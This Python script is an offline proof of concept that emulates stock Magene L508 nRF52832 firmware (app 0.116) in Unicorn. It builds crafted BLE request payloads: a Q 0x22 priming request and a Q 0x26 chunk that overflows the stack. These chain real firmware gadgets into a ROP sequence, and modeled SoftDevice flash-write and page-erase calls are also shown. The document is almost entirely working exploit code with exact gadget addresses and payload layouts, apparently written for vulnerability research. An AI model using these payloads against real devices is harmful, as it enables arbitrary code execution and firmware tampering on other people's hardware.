#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
poc_nrf_rop.py — offline ROP/code-execution proof for the stock Magene L508
nRF52832 Q 0x26 stack overflow (firmware 0.116, app base 0x26000).

STRICTLY OFFLINE. No BLE, hardware or live device is accessed. Real application
code bytes from stock_firmware/nrf52/L508_NRF52832_S313_APP.bin are loaded into
Unicorn 2.1.4 at their 0x26000 flash addresses.

Corrected constraints verified by this harness:
  * Every real invocation of the response builder FUN_000339e4 (0x339e4) is
    preceded by FUN_0003020c (0x3020c) or FUN_000301d8 (0x301d8), both of
    which clear the 0xff-byte response buffer at 0x2000741e to zero and then
    set response[7] to a status byte before starting the 0x339e4 timer.
  * Q 0x25 does not call the response builder. Its real handler path parses
    the request (0x303bc) and queues pending request 3 (0x30464 -> 0x2ffc8,
    MG 0x0e). A valid Q 0x25 request also must pass FUN_00030430, which
    requires req[4] == 1 and req[5] == 0x33. Therefore Q 0x25 cannot refresh
    response[5..6] while preserving a prior Q 0x22 response[8..16].
  * Only Q 0x22 node 1 gives a full attacker-chosen saved LR/saved PC (via
    node_info[2..5] -> response[9..12]). That same response necessarily has
    response[5] = req[5] with low nibble 3, so saved r4 is unaligned (...?3).
    The corrected chain accepts this and uses an unaligned-safe single-LDR
    gadget instead of ldm.w.

Chain summary (all addresses are real app flash code):
  1. Q 0x22 node 1 (req[4]=1, req[5]=0x13, req[6]=0x68), after the real
     AT32 type-0 path copies node_info and calls 0x3020c(0) to clear/status,
     makes response[5..8] = 0x20006813 (saved r4) and response[9..12] =
     0x000294df (saved LR/PC). r4 points into the fixed Q26 DATA_AREA
     0x20006804 (offset 0x0f), not into the stack.
  2. Q 0x26 chunk_len=256 with a valid node selector (req[4]=1, req[5]=0x33)
     copies 256 bytes over the DATA_AREA and over-reads response[0..12];
     data[248..255] = response[5..12] overwrite saved r4/LR in FUN_0002ff48.
  3. pop {r4,pc} enters 0x294de (dispatch_scheduled_events+0x16):
       ldrb r2,[r4] ; ldrh r1,[r4,#2] ; ldr r0,[r4,#0xc] ; ldr r3,[r4,#8]
       mla r0,r2,r1,r0 ; add.w r1,r3,r2,lsl #3 ; ldr.w r2,[r3,r2,lsl #3]
       ldrh r1,[r1,#4] ; blx r2
     With r4=0x20006813 and controlled fields it calls real FUN_0002e30c
     (r0=0x2000677f, r1=0x140, target=[0x20006840]=0x0002e30d).
  4. FUN_0002e30c performs its unbounded SP-relative stack copy from fixed
     RAM 0x2000677f, overwriting its saved LR with the pop gadget 0x2efcf and
     writing a ROP chain at its caller SP. No absolute stack address is used.
  5. pop {r0,r1,r2,r3,r4,pc} @ 0x2efce -> write-and-jump 0x30cc2 writes a
     marker at 0x20006a00 and branches through fixed DATA_AREA word
     0x200068a4 to the real app loop 0x3380c (nop ; b 0x3380c).

Modeled boundaries (explicitly labelled in output):
  - outbound transport calls 0x2fb84, 0x2f14c, 0x2f17c are stubbed to return;
  - timer_start 0x295c4 is stubbed (timer callback scheduling boundary);
  - FUN_0002e66c (0x2e66c, called by 0x30464 for pending-request state) is
    stubbed to return;
  - the AT32 type-0 response frame supplying the 10-byte node_info is modeled;
  - optional SVC 0x29/0x28 demos stub the SoftDevice SVC boundary.

Usage:
    .venv-emu/bin/python tools/poc_nrf_rop.py
"""

import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from unicorn import (
    Uc, UC_ARCH_ARM, UC_MODE_THUMB, UC_MODE_MCLASS, UC_HOOK_CODE, UC_PROT_ALL,
)
from unicorn.arm_const import (
    UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_R2, UC_ARM_REG_R3,
    UC_ARM_REG_R4, UC_ARM_REG_SP, UC_ARM_REG_LR, UC_ARM_REG_PC,
    UC_CPU_ARM_CORTEX_M4,
)

import poc_nrf_q26 as base

BASE = base.BASE
APP_BIN = base.APP_BIN
REQ_BUF = base.REQ_BUF            # 0x20007320, 0xfe bytes
RESP_BUF = base.RESP_BUF          # 0x2000741e, 0xff bytes
CHUNK_HDR = base.CHUNK_HDR        # 0x200067fc
DATA_AREA = base.DATA_AREA        # 0x20006804, 0x100 bytes
NODE_INFO = base.NODE_INFO        # 0x200067f0, 10 bytes
RAM_START = base.RAM_START
FLASH_END = base.FLASH_END
BLOCK_COPY = base.BLOCK_COPY

# nRF52832 has 64 KiB RAM at 0x20000000..0x2000ffff (not just the first
# 0x20008000 bytes), so the harness can model stacks near the real initial
# MSP value 0x20009688 as well as the older 0x20007900 convention.
FULL_RAM_END = 0x20010000

F_CHUNK = base.F_CHUNK            # FUN_00030390 @ 0x30390
F_FRAME = base.F_FRAME            # FUN_0002ff48 @ 0x2ff48
F_RESP = base.F_RESP              # FUN_000339e4 @ 0x339e4
F_REQHANDLER = 0x00030280         # FUN_00030280 @ 0x30280
F_CLEAR_RESP = 0x0003020c         # FUN_0003020c @ 0x3020c (clear 0xff + status + timer)
F_UART_DISPATCH = 0x000304fc      # dispatch_uart_frame
F_NODECOPY = 0x00030360           # FUN_00030360 (AT32 frame[5..14] -> node_info)
F_TIMER_START = 0x000295c4        # timer_start (stubbed SoftDevice timer boundary)
F_2E66C = 0x0002e66c              # FUN_0002e66c (pending-request state helper)
F_SEND_RESP = 0x0002f17c          # BLE response send (stubbed)
F_SEND_MG = 0x0002fb84            # MG frame send (stubbed)
F_SEND_AT = 0x0002f14c            # AT/W send (stubbed)

# Real app flash gadgets / functions used by the corrected chain
G_DISPATCH = 0x000294de           # dispatch_scheduled_events+0x16: unaligned-safe LDR/LDRH + blx
F_STACKCOPY = 0x0002e30c          # FUN_0002e30c: unbounded block_copy to stack
G_POP_R0_R1_R2_R3_R4_PC = 0x0002efce  # inside FUN_0002efa0
G_WRITE_AND_JUMP = 0x00030cc2     # inside FUN_00030cbe: str r1,[r0]; ldr r3,[r1]; bx r3
G_SAFE_LOOP = 0x0003380c          # inside FUN_000337b8: nop ; b 0x3380c
SVC_FLASH_WRITE = 0x00032e64      # svc #0x29 inside FUN_00032e0c
SVC_PAGE_ERASE = 0x00032e6e       # svc #0x28 inside FUN_00032e0c

MARKER_ADDR = 0x20006a00          # scratch marker word (outside DATA_AREA)
# Fixed controlled slot inside DATA_AREA: 0x20006804 + 0xa0 = req[171].
MARKER_LOOP_SLOT = 0x200068a4     # holds 0x0003380d (loop target)
SVC_SOURCE_SLOT = 0x200068c0      # DATA_AREA + 0xbc = req[199], modeled flash-write source word

# Fixed r4 target inside DATA_AREA (offset 0x0f -> address ...813, low nibble 3
# because Q22 node 1 response forces response[5]=req[5] with low nibble 3).
# DATA_AREA[0x0f..0x1e] = request[26..41] holds the descriptor for 0x294de.
P_DESC = DATA_AREA + 0x0f         # 0x20006813
D_TARGET_LEN = DATA_AREA + 0x3c   # 0x20006840, aligned: [target u32][len u16]
# Stage-2 source pointer: source offset 261 (saved r4), 265 (saved LR), 269
# (caller SP chain) land on DATA_AREA+0x80, +0x84, +0x88 respectively.
#   0x2000677f + 261 = 0x20006884 = DATA_AREA + 0x80
STAGE2_SRC = 0x2000677f
STAGE2_LEN = 0x140

PAYLOAD_BUF = 0x20007100          # modeled BLE write payload buffer
FRAME_BUF = 0x20007000            # modeled AT32 type-0 response frame
SENTINEL_RET = 0x20006000         # mapped RAM sentinel used as a stop/return target


def make_node(gadget_pc):
    node = bytearray(10)
    node[0] = 0x20                                # -> response[8], r4 high byte
    node[2:6] = struct.pack("<I", gadget_pc | 1)  # -> response[9..12], saved LR/PC
    return bytes(node)


def make_q22_request():
    # Q 0x22 node 1. req[4]=1 selects node 1. The response builder's Q22
    # node-1 branch requires req[5] & 0xf == 3; req[5]=0x13 gives
    # response[5]=0x13, and req[6]=0x68 gives response[6]=0x68. With
    # response[7]=0 and response[8]=0x20 -> saved r4 = 0x20006813.
    req = bytearray(0xfe)
    req[0] = 0x51
    req[1] = 0x22
    req[2] = 0x05
    req[3] = 0x00
    req[4] = 0x01
    req[5] = 0x13
    req[6] = 0x68
    return bytes(req)


def _build_q26_base():
    req = bytearray(0xfe)
    req[0] = 0x51
    req[1] = 0x26
    req[2] = (11 + 256) & 0xFF
    req[3] = ((11 + 256) >> 8) & 0xFF
    req[4] = 0x01
    req[5] = 0x33                     # passes FUN_00030430 (req[4]=1, req[5]=0x33)
    req[6] = 0x00
    # Q 0x26 chunk header starts at req+7: pkt_idx @ req[7..8], len @ req[9..10]
    req[7] = 0x00
    req[8] = 0x01                     # pkt_idx = 0x0100
    req[9] = 0x00
    req[10] = 0x01                    # chunk_len = 256
    # Descriptor at DATA_AREA[0x0f] == request[26]:
    #   [P+0]  a = 0 (byte)
    #   [P+2]  b = 0 (u16)
    #   [P+8]  d = D_TARGET_LEN (u32)
    #   [P+0xc] c = STAGE2_SRC (u32)
    req[26] = 0x00
    struct.pack_into("<H", req, 28, 0x0000)
    struct.pack_into("<I", req, 34, D_TARGET_LEN)
    struct.pack_into("<I", req, 38, STAGE2_SRC)
    # [d] target (Thumb bit set) and [d+4] u16 length; DATA_AREA[0x3c] = req[71]
    struct.pack_into("<I", req, 71, F_STACKCOPY | 1)
    struct.pack_into("<H", req, 75, STAGE2_LEN)
    # Stage-2 copy blob at DATA_AREA[0x80] = req[139]:
    # saved r4 @ data[0x80], saved LR @ data[0x84], caller-SP chain @ data[0x88]
    struct.pack_into("<I", req, 139, 0)                     # saved r4 (unused)
    struct.pack_into("<I", req, 143, G_POP_R0_R1_R2_R3_R4_PC | 1)
    return req


def make_q26_rop_payload():
    req = _build_q26_base()
    struct.pack_into(
        "<IIIIII", req, 147,
        MARKER_ADDR,            # pop r0: marker address
        MARKER_LOOP_SLOT,       # pop r1: fixed controlled slot with loop target
        0,                      # pop r2
        0,                      # pop r3
        0,                      # pop r4
        G_WRITE_AND_JUMP | 1,   # pop pc: write marker, branch through [r1]
    )
    struct.pack_into("<I", req, 171, G_SAFE_LOOP | 1)        # DATA_AREA[0xa0] = loop target
    return bytes(req)


def make_q26_svc_payload(svc_site, r0, r1, r2, source_word=0xDEADBEEF):
    req = _build_q26_base()
    struct.pack_into(
        "<IIIIII", req, 147,
        r0,
        r1,
        r2,
        0,
        0,
        svc_site | 1,
    )
    # Fixed controlled word at DATA_AREA[0xbc] = req[199] for SVC 0x29 source.
    struct.pack_into("<I", req, 199, source_word & 0xFFFFFFFF)
    return bytes(req)


class RopEmu:
    def __init__(self):
        self.uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB | UC_MODE_MCLASS)
        self.uc.ctl_set_cpu_model(UC_CPU_ARM_CORTEX_M4)
        self.uc.mem_map(RAM_START, FULL_RAM_END - RAM_START, UC_PROT_ALL)
        self.uc.mem_map(BASE, FLASH_END - BASE, UC_PROT_ALL)
        with open(APP_BIN, "rb") as fh:
            blob = fh.read()
        self.uc.mem_write(BASE, blob)
        self.stubs = {}
        self.stops = set()
        self.trace = []
        self.stub_calls = []
        self.timer_starts = []
        self.stop_hit = None
        self.uc.hook_add(UC_HOOK_CODE, self._hook)

    def _hook(self, uc, address, size, user_data):
        addr = address & ~1
        self.trace.append(addr)
        if addr in self.stubs:
            self.stubs[addr](uc)
            return
        if addr in self.stops:
            self.stop_hit = addr
            uc.emu_stop()

    def reset_ram(self):
        self.uc.mem_write(RAM_START, b"\x00" * (FULL_RAM_END - RAM_START))

    def write(self, addr, data):
        self.uc.mem_write(addr, bytes(data))

    def mem(self, addr, n):
        return bytes(self.uc.mem_read(addr, n))

    def reg(self, r, v):
        self.uc.reg_write(r, v)

    def read_reg(self, r):
        return self.uc.reg_read(r)

    def pc(self):
        return self.uc.reg_read(UC_ARM_REG_PC) & ~1

    def add_return_stub(self, addr, label, retval=0):
        def stub(uc, _label=label, _val=retval):
            self.stub_calls.append(_label)
            uc.reg_write(UC_ARM_REG_R0, _val)
            lr = uc.reg_read(UC_ARM_REG_LR)
            uc.reg_write(UC_ARM_REG_PC, lr | 1)
        self.stubs[addr] = stub

    def install_common_stubs(self):
        # Outbound transport and scheduler/state boundaries. None of these
        # overwrite the stack frames used by the proof on real hardware; they
        # are modeled as immediate returns here.
        self.add_return_stub(F_SEND_MG, "MODEL FUN_0002fb84 (MG frame send)")
        self.add_return_stub(F_SEND_AT, "MODEL FUN_0002f14c (AT/W send)")
        self.add_return_stub(F_SEND_RESP, "MODEL FUN_0002f17c (BLE response send)")
        self.add_return_stub(F_2E66C, "MODEL FUN_0002e66c (pending-request state)")

        def timer_stub(uc, emu=self):
            emu.timer_starts.append((
                uc.reg_read(UC_ARM_REG_R0),
                uc.reg_read(UC_ARM_REG_R1),
                uc.reg_read(UC_ARM_REG_R2),
            ))
            uc.reg_write(UC_ARM_REG_R0, 0)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR) | 1)
        self.stubs[F_TIMER_START] = timer_stub

    def run(self, start, stop=None, max_steps=300000):
        self.stops = {stop} if stop is not None else set()
        self.stop_hit = None
        self.uc.reg_write(UC_ARM_REG_PC, start | 1)
        try:
            self.uc.emu_start(start | 1, 0, count=max_steps)
        except Exception as e:
            print("  [emulation error] %s at PC=0x%08x" % (e, self.pc()))
        return self.pc()


def run_to_sentinel(emu, start, stack_top, max_steps=200000):
    emu.reg(UC_ARM_REG_SP, stack_top)
    emu.reg(UC_ARM_REG_LR, SENTINEL_RET | 1)
    return emu.run(start, SENTINEL_RET, max_steps=max_steps)


def prime_q22_response(emu, stack_top, node):
    """
    Simulate the real Q 0x22 node-1 response sequence:
      1. BLE request handler FUN_00030280 copies the Q22 request to REQ_BUF
         and queues pending request 0 (via 0x30464(0)); no response clear.
      2. AT32 type-0 frame arrives -> dispatch_uart_frame 0x304fc calls
         0x30360 (node_info copy) then real FUN_0003020c(0), which clears the
         0xff-byte response buffer to zero, sets response[7]=0 and starts the
         0x339e4 timer callback (timer_start stubbed).
      3. Timer callback FUN_000339e4 copies req[0..6] -> response[0..6] and
         writes the Q22 node-1 fields response[8..16]. After send it clears
         REQ_BUF to zero.
    """
    q22 = make_q22_request()
    emu.write(PAYLOAD_BUF, q22)
    # Dirty response buffer to prove 0x30280 (Q22) does not clear it and
    # 0x3020c does.
    emu.write(RESP_BUF, b"\xaa" * 0x20)
    emu.reg(UC_ARM_REG_R0, PAYLOAD_BUF)
    emu.reg(UC_ARM_REG_R1, 0xfe)
    end = run_to_sentinel(emu, F_REQHANDLER, stack_top)
    assert end == SENTINEL_RET, hex(end)
    assert emu.mem(REQ_BUF, 7) == q22[:7]
    assert emu.mem(RESP_BUF, 17) == b"\xaa" * 17, "Q22 handler unexpectedly cleared response"
    assert emu.mem(0x20003816, 1)[0] == 0, "pending request should be 0"
    assert not emu.timer_starts, "Q22 request handler must not start response timer"

    # Real AT32 type-0 response frame: type at byte[2]=0, node_info at [5..14].
    frame = bytearray(32)
    frame[2] = 0x00
    frame[5:15] = node
    emu.write(FRAME_BUF, bytes(frame))
    emu.reg(UC_ARM_REG_R0, FRAME_BUF)
    emu.reg(UC_ARM_REG_SP, stack_top)
    emu.reg(UC_ARM_REG_LR, SENTINEL_RET | 1)
    end = emu.run(F_UART_DISPATCH, 0x000305b4, max_steps=20000)
    assert end == 0x000305b4, hex(end)
    assert emu.mem(NODE_INFO, 10) == node
    # Real FUN_0003020c executed: buffer zeroed, status byte 0, timer started.
    assert emu.mem(RESP_BUF, 0x20) == b"\x00" * 0x20
    assert emu.mem(RESP_BUF + 7, 1)[0] == 0
    assert len(emu.timer_starts) == 1
    assert emu.timer_starts[0][0] == 0x20007300  # timer object from [0x35138]
    assert emu.timer_starts[0][1] == 0x10        # 16-tick response delay

    # Run the real timer callback response builder to completion.
    emu.reg(UC_ARM_REG_SP, stack_top)
    end = run_to_sentinel(emu, F_RESP, stack_top, max_steps=50000)
    assert end == SENTINEL_RET, hex(end)
    assert emu.mem(REQ_BUF, 1) == b"\x00", "response builder should clear REQ_BUF after send"
    resp = emu.mem(RESP_BUF, 17)
    expect_tail = bytes([
        node[0], node[2], node[3], node[4], node[5],
        node[6], node[7], node[8], 0x00,
    ])
    assert resp[8:17] == expect_tail, (resp[8:17].hex(" "), expect_tail.hex(" "))
    return resp


def run_q26_request(emu, stack_top, req):
    """Run real FUN_00030280 for a Q 0x26 request (copies to REQ_BUF, node
    check 0x30430, chunk copy 0x30390, pending request 4)."""
    emu.write(PAYLOAD_BUF, req)
    emu.reg(UC_ARM_REG_R0, PAYLOAD_BUF)
    emu.reg(UC_ARM_REG_R1, 0xfe)
    end = run_to_sentinel(emu, F_REQHANDLER, stack_top, max_steps=100000)
    assert end == SENTINEL_RET, hex(end)
    assert emu.mem(0x20003816, 1)[0] == 4, "Q26 should queue pending request 4"
    hdr = emu.mem(CHUNK_HDR, 8)
    chunk_len, pkt_idx, counter = struct.unpack("<HHI", hdr)
    assert chunk_len == 256 and pkt_idx == 0x0100 and counter == 256, hdr.hex()
    return emu.mem(DATA_AREA, 0x100)


def run_frame_builder_to_gadget(emu, stack_top):
    emu.reg(UC_ARM_REG_R4, 0x11223344)
    emu.reg(UC_ARM_REG_LR, 0xAABBCCDD)
    emu.reg(UC_ARM_REG_SP, stack_top)
    end = emu.run(F_FRAME, G_DISPATCH, max_steps=300000)
    assert end == G_DISPATCH, "expected gadget 0x%08x, got 0x%08x" % (G_DISPATCH, end)
    assert emu.read_reg(UC_ARM_REG_SP) == stack_top
    assert emu.read_reg(UC_ARM_REG_R4) == P_DESC
    saved_r4 = struct.unpack("<I", emu.mem(stack_top - 8, 4))[0]
    saved_lr = struct.unpack("<I", emu.mem(stack_top - 4, 4))[0]
    assert saved_r4 == P_DESC and saved_lr == (G_DISPATCH | 1)
    return saved_r4, saved_lr


def run_real_chain(stack_top, verbose=False):
    emu = RopEmu()
    emu.reset_ram()
    emu.install_common_stubs()

    node = make_node(G_DISPATCH)
    resp = prime_q22_response(emu, stack_top, node)
    r4_from_resp = struct.unpack("<I", resp[5:9])[0]
    lr_from_resp = struct.unpack("<I", resp[9:13])[0]
    assert r4_from_resp == P_DESC, hex(r4_from_resp)
    assert lr_from_resp == (G_DISPATCH | 1), hex(lr_from_resp)

    req = make_q26_rop_payload()
    data = run_q26_request(emu, stack_top, req)
    # DATA_AREA tail over-read from response[4..12]: data[247..255] =
    # response[4..12]; saved r4/LR = data[248..255] = response[5..12].
    assert data[248:252] == resp[5:9]
    assert data[252:256] == resp[9:13]
    assert data[0x80:0xa4] == req[139:175]

    saved_r4, saved_lr = run_frame_builder_to_gadget(emu, stack_top)
    if verbose:
        print("  Q22 real path: 0x3020c cleared response, status=0; builder -> "
              "response[5..8]=0x%08x, response[9..12]=0x%08x" %
              (r4_from_resp, lr_from_resp))
        print("  Q26 node check + chunk copy: pending=4, chunk_len=256, pkt_idx=0x0100")
        print("  frame builder epilogue -> r4=0x%08x, PC=0x%08x, SP=0x%08x (modeled)" %
              (saved_r4, saved_lr, emu.read_reg(UC_ARM_REG_SP)))
        print("  fixed descriptor P @ 0x%08x (DATA_AREA+0x0f): a=0, d=0x%08x, c=0x%08x" %
              (P_DESC, D_TARGET_LEN, STAGE2_SRC))
        print("  target/len table @ 0x%08x: target=0x%08x len=0x%03x" %
              (D_TARGET_LEN,
               struct.unpack("<I", emu.mem(D_TARGET_LEN, 4))[0],
               struct.unpack("<H", emu.mem(D_TARGET_LEN + 4, 2))[0]))

    emu.trace.clear()
    end = emu.run(G_DISPATCH, G_SAFE_LOOP, max_steps=400000)
    assert end == G_SAFE_LOOP, hex(end)
    marker = struct.unpack("<I", emu.mem(MARKER_ADDR, 4))[0]
    loop_word = struct.unpack("<I", emu.mem(MARKER_LOOP_SLOT, 4))[0]
    assert marker == MARKER_LOOP_SLOT, hex(marker)
    assert loop_word == (G_SAFE_LOOP | 1), hex(loop_word)

    important = [
        G_DISPATCH, F_STACKCOPY, BLOCK_COPY, G_POP_R0_R1_R2_R3_R4_PC,
        G_WRITE_AND_JUMP, G_SAFE_LOOP,
    ]
    for a in important:
        assert a in emu.trace, "address 0x%08x not in trace" % a

    if verbose:
        print("  first gadget 0x%08x -> FUN_0002e30c (0x%08x) -> pop 0x%08x -> "
              "write/jump 0x%08x -> loop 0x%08x" %
              (G_DISPATCH, F_STACKCOPY, G_POP_R0_R1_R2_R3_R4_PC,
               G_WRITE_AND_JUMP, G_SAFE_LOOP))
        print("  marker 0x%08x = 0x%08x; slot 0x%08x = 0x%08x" %
              (MARKER_ADDR, marker, MARKER_LOOP_SLOT, loop_word))
        print("  real-code trace hits: " +
              ", ".join("0x%08x" % a for a in important))
        print("  modeled stubs called: %s" % ", ".join(emu.stub_calls))

    # Prove the terminal loop really loops.
    emu.trace.clear()
    emu.run(G_SAFE_LOOP, stop=None, max_steps=12)
    assert emu.pc() in (G_SAFE_LOOP, G_SAFE_LOOP + 2), hex(emu.pc())

    return {
        "r4": saved_r4,
        "lr": saved_lr,
        "marker": marker,
        "loop_word": loop_word,
        "resp": resp,
        "trace_important": [a for a in emu.trace if a in important],
    }


def demo_real_code_rop():
    print("=" * 78)
    print("A. REAL-CODE ROP PROOF (stock app 0.116, no firmware modified)")
    print("=" * 78)
    # Use a stack top below the real initial MSP 0x20009688; the old modeled
    # 0x20007900 value is checked too to prove stack-address independence.
    r1 = run_real_chain(0x20009600, verbose=True)

    req = make_q26_rop_payload()
    assert struct.pack("<I", 0x20007900) not in req
    assert struct.pack("<I", 0x20007840) not in req
    r2 = run_real_chain(0x20007900, verbose=False)
    assert r2["r4"] == r1["r4"] and r2["lr"] == r1["lr"]
    assert r2["marker"] == r1["marker"] and r2["loop_word"] == r1["loop_word"]
    print("  stack independence: identical result with S=0x20009600 and "
          "S=0x20007900; payload contains no absolute stack address")
    print("  (r4 points to fixed Q26 DATA_AREA 0x%08x, not to a stack buffer)" %
          P_DESC)
    print()


def demo_old_q25_invalidation():
    print("=" * 78)
    print("B. WHY THE OLD Q 0x25 PRIMING IS INVALID (real code constraints)")
    print("=" * 78)

    # 1) The old synthetic Q25 request (req[4]=0, req[5]=0x40, req[6]=0x78)
    #    fails the real node check FUN_00030430 and clears the response buffer.
    emu = RopEmu()
    emu.reset_ram()
    emu.install_common_stubs()
    old_q25 = bytearray(0xfe)
    old_q25[0] = 0x51
    old_q25[1] = 0x25
    old_q25[2] = 0x00
    old_q25[3] = 0x00
    old_q25[4] = 0x00
    old_q25[5] = 0x40
    old_q25[6] = 0x78
    emu.write(RESP_BUF, b"\x55" * 0x20)
    emu.write(PAYLOAD_BUF, bytes(old_q25))
    emu.reg(UC_ARM_REG_R0, PAYLOAD_BUF)
    emu.reg(UC_ARM_REG_R1, 0xfe)
    end = run_to_sentinel(emu, F_REQHANDLER, 0x20009600)
    assert end == SENTINEL_RET, hex(end)
    resp_after_clear = emu.mem(RESP_BUF, 17)
    assert resp_after_clear == b"\x00" * 7 + b"\x03" + b"\x00" * 9, resp_after_clear.hex(" ")
    assert len(emu.timer_starts) == 1 and emu.timer_starts[0][1] == 0x10
    # Response builder then runs with the Q25 request (status 3 from clear):
    emu.reg(UC_ARM_REG_SP, 0x20009600)
    end = run_to_sentinel(emu, F_RESP, 0x20009600, max_steps=50000)
    assert end == SENTINEL_RET, hex(end)
    resp_old = emu.mem(RESP_BUF, 17)
    assert resp_old[5:9] == bytes([0x40, 0x78, 0x03, 0x00]), resp_old.hex(" ")
    assert resp_old[9:13] == b"\x00\x00\x00\x00"
    print("  old Q25 req[4]=0,req[5]=0x40,req[6]=0x78:")
    print("    fails FUN_00030430 -> 0x3020c(3): response cleared to 0, "
          "status=3, timer started")
    print("    after builder: response[5..8]=%s (r4=0x00037840), "
          "response[9..12]=0 (saved LR=0)" % resp_old[5:9].hex(" "))
    print("    => not aligned 0x20007840 and Q22 saved LR is destroyed")

    # 2) Even a valid Q25 (req[4]=1, req[5]=0x33) does NOT invoke 0x339e4:
    #    it queues pending 3 -> send_pending_request -> FUN_0002ffc8 (MG 0x0e).
    emu2 = RopEmu()
    emu2.reset_ram()
    emu2.install_common_stubs()
    valid_q25 = bytearray(0xfe)
    valid_q25[0] = 0x51
    valid_q25[1] = 0x25
    valid_q25[2] = 0x04
    valid_q25[3] = 0x00
    valid_q25[4] = 0x01
    valid_q25[5] = 0x33
    valid_q25[6] = 0x78
    emu2.write(RESP_BUF, b"\x55" * 0x20)   # pretend prior Q22 response is present
    emu2.write(PAYLOAD_BUF, bytes(valid_q25))
    emu2.reg(UC_ARM_REG_R0, PAYLOAD_BUF)
    emu2.reg(UC_ARM_REG_R1, 0xfe)
    end = run_to_sentinel(emu2, F_REQHANDLER, 0x20009600)
    assert end == SENTINEL_RET, hex(end)
    assert emu2.mem(0x20003816, 1)[0] == 3
    assert not emu2.timer_starts, "valid Q25 handler must not start 0x339e4 timer"
    assert emu2.mem(RESP_BUF, 17) == b"\x55" * 17   # Q25 handler never touches resp

    # Hypothetical Q25 response-builder invocation through the real clear path:
    # 0x3020c(0) clears response[8..16] to zero before 0x339e4 runs.
    emu2.reg(UC_ARM_REG_R0, 0)
    end = run_to_sentinel(emu2, F_CLEAR_RESP, 0x20009600)
    assert end == SENTINEL_RET, hex(end)
    emu2.reg(UC_ARM_REG_SP, 0x20009600)
    end = run_to_sentinel(emu2, F_RESP, 0x20009600, max_steps=50000)
    assert end == SENTINEL_RET, hex(end)
    resp_valid = emu2.mem(RESP_BUF, 17)
    assert resp_valid[5:9] == bytes([0x33, 0x78, 0x00, 0x00]), resp_valid.hex(" ")
    assert resp_valid[9:13] == b"\x00\x00\x00\x00"
    print("  valid Q25 req[4]=1,req[5]=0x33,req[6]=0x78:")
    print("    handler queues pending=3 -> 0x2ffc8 (MG 0x0e); model timer count=0")
    print("    even forced clear+builder: response[5..8]=%s "
          "(r4=0x00007833, not RAM), response[9..12]=0" % resp_valid[5:9].hex(" "))
    print("    => Q25 cannot refresh aligned r4 while preserving Q22 saved LR")
    print()


def demo_modeled_svc():
    print("=" * 78)
    print("C. MODELED SoftDevice SVC CHAINS (boundary stubbed, NOT real S313)")
    print("=" * 78)

    for label, svc_site, svc_num, args, desc in [
        ("SVC 0x29 flash write @ app page 0x26000",
         SVC_FLASH_WRITE, 0x29,
         (0x00026000, SVC_SOURCE_SLOT, 1),
         "dst=0x26000 src=0x200068c0 len=1 word"),
        ("SVC 0x28 page erase @ app page 0x26000 (page 0x26)",
         SVC_PAGE_ERASE, 0x28,
         (0x00000026, 0, 0),
         "page=0x26 (0x26000)"),
    ]:
        emu = RopEmu()
        emu.reset_ram()
        emu.install_common_stubs()
        node = make_node(G_DISPATCH)
        prime_q22_response(emu, 0x20009600, node)
        req = make_q26_svc_payload(svc_site, *args)
        run_q26_request(emu, 0x20009600, req)
        run_frame_builder_to_gadget(emu, 0x20009600)

        recorded = {}

        def svc_hook(uc, _rec=recorded, _num=svc_num):
            _rec["svc"] = _num
            _rec["r0"] = uc.reg_read(UC_ARM_REG_R0)
            _rec["r1"] = uc.reg_read(UC_ARM_REG_R1)
            _rec["r2"] = uc.reg_read(UC_ARM_REG_R2)
            if _rec["r1"]:
                _rec["src_word"] = struct.unpack("<I", uc.mem_read(_rec["r1"], 4))[0]
            uc.reg_write(UC_ARM_REG_R0, 0)          # modeled success
            uc.reg_write(UC_ARM_REG_PC, G_SAFE_LOOP | 1)
        emu.stubs[svc_site] = svc_hook

        end = emu.run(G_DISPATCH, G_SAFE_LOOP, max_steps=400000)
        assert end == G_SAFE_LOOP, hex(end)
        assert recorded.get("svc") == svc_num, recorded
        assert svc_site in emu.trace
        print("  %s" % label)
        print("    %s" % desc)
        print("    modeled SVC #0x%02x args: r0=0x%08x r1=0x%08x r2=0x%08x%s" % (
            recorded["svc"], recorded["r0"], recorded["r1"], recorded["r2"],
            (" src_word=0x%08x" % recorded["src_word"]) if "src_word" in recorded else ""))
        print("    -> hook reports success (r0=0) and transfers to safe loop 0x%08x" % end)
        print("    NOTE: no SoftDevice executed; this is a modeled SVC boundary only.")
    print()


def main():
    print("poc_nrf_rop.py — offline Unicorn ROP proof, L508 app 0.116 (base 0x26000)")
    print("app binary: %s (%d bytes)" % (APP_BIN, os.path.getsize(APP_BIN)))
    print()
    demo_real_code_rop()
    demo_old_q25_invalidation()
    demo_modeled_svc()
    print("=" * 78)
    print("All assertions passed.")
    print("=" * 78)


if __name__ == "__main__":
    main()
